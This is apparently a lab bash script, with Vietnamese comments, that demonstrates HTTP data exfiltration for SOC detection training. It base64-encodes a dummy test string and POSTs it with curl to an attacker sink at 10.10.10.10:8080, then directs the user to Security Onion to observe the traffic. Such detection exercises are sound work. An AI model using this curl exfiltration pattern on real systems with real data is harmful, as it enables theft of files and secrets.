#!/bin/bash
# =====================================================================
#  UC06 - DEMO HTTP Data Exfiltration
#  Chay TREN MAY VIC (Ubuntu 22) 10.10.10.20  -->  ATK 10.10.10.10:8080 (sink.py)
#  TIEN QUYET: tren Kali da chay 'python3 -I atk_sink.py' (dang lang nghe).
#  Chay:  bash vic_demo_exfil.sh
# =====================================================================
set -u
SINK=10.10.10.10:8080
CYN='\e[1;36m'; YEL='\e[1;33m'; GRN='\e[1;32m'; NC='\e[0m'
say(){ echo -e "\n${CYN}==> $*${NC}"; }

clear
echo -e "${YEL}=====================================================${NC}"
echo -e "${YEL}  UC06 - DEMO HTTP DATA EXFILTRATION${NC}"
echo -e "${YEL}  VIC 10.10.10.20 (gia dinh da bi chiem) --> ATK ${SINK}${NC}"
echo -e "${YEL}=====================================================${NC}"
sleep 2

say "Buoc 1/2 - Ma hoa du lieu TEST (KHONG phai du lieu thuc) bang base64"
echo "lab-test-data-123" | base64
sleep 1

say "Buoc 2/2 - Gui POST chuoi base64 toi ATK (mo phong exfil qua HTTP)"
echo -e "${YEL}echo \"lab-test-data-123\" | base64 | curl -X POST --data-binary @- http://${SINK}/upload${NC}"
sleep 1
echo "lab-test-data-123" | base64 | curl -s -X POST --data-binary @- "http://${SINK}/upload"
echo
sleep 2

say "XONG phan exfiltration."
echo -e "${GRN}Da gui 1 POST chua chuoi base64 toi ${SINK}/upload. Kiem tra terminal Kali thay dong [sink] ... la thanh cong.${NC}"
echo -e "${GRN}Gio mo SOC Console https://10.10.1.2 de xem Security Onion ghi nhan + dung CyberChef giai ma.${NC}"
